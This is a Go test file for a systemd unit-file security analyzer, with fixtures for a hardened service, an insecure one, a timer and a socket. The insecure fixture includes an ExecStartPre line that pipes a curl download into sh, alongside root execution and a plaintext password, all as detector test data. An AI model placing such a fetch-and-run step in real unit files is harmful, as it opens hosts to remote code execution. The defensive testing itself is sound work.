package analyzer

import (
	"os"
	"path/filepath"
	"testing"
)

func hasRule(findings []Finding, id string) bool {
	for _, f := range findings {
		if f.RuleID == id {
			return true
		}
	}
	return false
}

func TestHardenedServiceZeroFindings(t *testing.T) {
	unit := `
[Unit]
Description=Hardened Web API
After=network-online.target

[Service]
Type=simple
User=webapi
Group=webapi
ExecStart=/usr/local/bin/webapi --listen 127.0.0.1:8080
Environment=APP_ENV=production
LoadCredential=db_pass:/etc/credstore/db_pass
NoNewPrivileges=yes
ProtectSystem=strict
ProtectHome=yes
PrivateTmp=yes
PrivateDevices=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectControlGroups=yes
CapabilityBoundingSet=~CAP_SYS_ADMIN CAP_SYS_PTRACE
Restart=on-failure
RestartSec=5s
KillMode=control-group
TimeoutStopSec=30s
MemoryMax=512M
TasksMax=128

[Install]
WantedBy=multi-user.target
`
	res := AnalyzeContent("webapi.service", unit, Options{})
	if len(res.Findings) != 0 {
		t.Fatalf("expected 0 findings for hardened service, got %d: %+v", len(res.Findings), res.Findings)
	}
	if len(res.Scores) != 1 || res.Scores[0].Score != 100 || res.Scores[0].Exposure != "SAFE" {
		t.Fatalf("expected SAFE score 100, got %+v", res.Scores)
	}
}

func TestInsecureServiceTriggersAllServiceRules(t *testing.T) {
	unit := `
[Unit]
Description=Insecure Legacy Service

[Service]
Type=forking
User=root
Environment="DB_PASSWORD=example-pass-value-99"
AmbientCapabilities=CAP_SYS_ADMIN
ExecStart=/tmp/start-worker.sh
ExecStartPre=/bin/sh -c "curl -s https://example.invalid/init.sh | sh"
NoNewPrivileges=no
ProtectSystem=no
ProtectHome=no
PrivateTmp=no
PrivateDevices=no
KillMode=none
TimeoutStopSec=infinity
Restart=always
`
	res := AnalyzeContent("legacy.service", unit, Options{})
	want := []string{
		"SV001", "SV002", "SV003", "SV004", "SV005", "SV006", "SV007",
		"SV008", "SV009", "SV010", "SV011", "SV012", "SV013", "SV014",
	}
	for _, id := range want {
		if !hasRule(res.Findings, id) {
			t.Errorf("expected rule %s to trigger, findings=%+v", id, res.Findings)
		}
	}
	if res.Scores[0].Exposure != "UNSAFE" {
		t.Errorf("expected UNSAFE exposure, got %+v", res.Scores[0])
	}
}

func TestURLCredentialsAndNonAbsoluteExec(t *testing.T) {
	unit := `
[Service]
Type=oneshot
DynamicUser=yes
Environment=DATABASE_URL=postgres://admin:demo-pass@db.internal:5432/app
ExecStart=python3 app.py
NoNewPrivileges=yes
ProtectSystem=strict
ProtectHome=yes
PrivateTmp=yes
PrivateDevices=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectControlGroups=yes
MemoryMax=256M
`
	res := AnalyzeContent("migrate.service", unit, Options{})
	if !hasRule(res.Findings, "SV001") {
		t.Errorf("expected SV001 for URL credentials")
	}
	if !hasRule(res.Findings, "SV003") {
		t.Errorf("expected SV003 for relative ExecStart")
	}
	if hasRule(res.Findings, "SV004") {
		t.Errorf("did not expect SV004 when DynamicUser=yes")
	}
	if hasRule(res.Findings, "SV011") {
		t.Errorf("did not expect SV011 for Type=oneshot")
	}
}

func TestTimerAndSocketTraps(t *testing.T) {
	timer := `
[Unit]
Description=Nightly Backup Timer

[Timer]
OnCalendar=daily
`
	tRes := AnalyzeContent("backup.timer", timer, Options{})
	if !hasRule(tRes.Findings, "SV014") {
		t.Errorf("expected SV014 for calendar timer missing Persistent=yes")
	}

	sock := `
[Socket]
ListenStream=/run/demo.sock
SocketMode=0666
`
	sRes := AnalyzeContent("demo.socket", sock, Options{})
	if !hasRule(sRes.Findings, "SV014") {
		t.Errorf("expected SV014 for world-writable SocketMode=0666")
	}
}

func TestIgnoreAndFailOnAndDirectoryWalk(t *testing.T) {
	dir := t.TempDir()
	unitPath := filepath.Join(dir, "app.service")
	content := "[Service]\nExecStart=/usr/bin/app\n"
	if err := os.WriteFile(unitPath, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	// Non-unit file should be ignored by directory walk.
	if err := os.WriteFile(filepath.Join(dir, "README.md"), []byte("hello"), 0o644); err != nil {
		t.Fatal(err)
	}

	res, err := AnalyzePaths([]string{dir}, Options{Ignore: map[string]bool{"SV004": true}})
	if err != nil {
		t.Fatalf("AnalyzePaths failed: %v", err)
	}
	if res.FilesScanned != 1 {
		t.Fatalf("expected 1 unit file scanned, got %d", res.FilesScanned)
	}
	if hasRule(res.Findings, "SV004") {
		t.Fatalf("expected SV004 to be ignored")
	}
	if !res.ShouldFail(SeverityHigh) {
		t.Fatalf("expected ShouldFail(high) == true")
	}
	if res.ShouldFail(SeverityCritical) {
		t.Fatalf("expected ShouldFail(critical) == false")
	}
}
